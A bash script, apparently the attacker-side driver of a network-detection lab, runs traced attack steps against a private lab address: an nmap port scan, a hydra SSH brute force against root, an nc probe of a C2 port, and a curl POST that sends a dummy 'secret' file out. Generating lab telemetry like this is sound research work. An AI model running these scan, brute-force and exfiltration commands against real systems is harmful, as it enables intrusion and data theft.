#!/bin/bash
# Attacker-side step executor. Usage: attacker_steps.sh <step_id> <technique>
set -u
ID=$1
TECH=$2
OUT=/out
RUN=${LAB_RUN:-run}
TRACE="strace -ttt -f -yy -e trace=connect,getsockname,write,close,sendto"
LOG="$OUT/strace_${ID}_${TECH}_attacker.log"

case "$TECH" in
  recon)
    DELAY=${RECON_DELAY:-}
    if [ -n "$DELAY" ]; then
      $TRACE -o "$LOG" nmap -sT -p 22,8080 --scan-delay "$DELAY" \
        10.77.250.10 >/dev/null 2>&1
    else
      $TRACE -o "$LOG" nmap -sT -p 22,8080 10.77.250.10 >/dev/null 2>&1
    fi
    ;;
  ssh_brute)
    if [ -n "${BRUTE_SLOW:-}" ]; then
      # Delay the brute phase so its connects overlap a concurrent scan.
      sleep 0.4
    fi
    printf 'wrongpass\nlabpass\n' > /tmp/pass.txt
    $TRACE -o "$LOG" hydra -l root -P /tmp/pass.txt -t 4 -f \
      ssh://10.77.250.10 >/dev/null 2>&1
    ;;
  c2_connect)
    $TRACE -o "$LOG" nc -zv 10.77.250.10 4444 >/dev/null 2>&1
    ;;
  exfil_post)
    printf 'EXFILTRATED-SECRET-DATA-0123456789abcdef\n' > /tmp/exfil.txt
    $TRACE -o "$LOG" curl -s -X POST --data-binary @/tmp/exfil.txt \
      http://10.77.250.10:8080/upload >/dev/null 2>&1
    ;;
  *)
    echo "unknown attacker technique: $TECH" >&2
    exit 1
    ;;
esac
touch "$OUT/done_${RUN}_${ID}.txt"
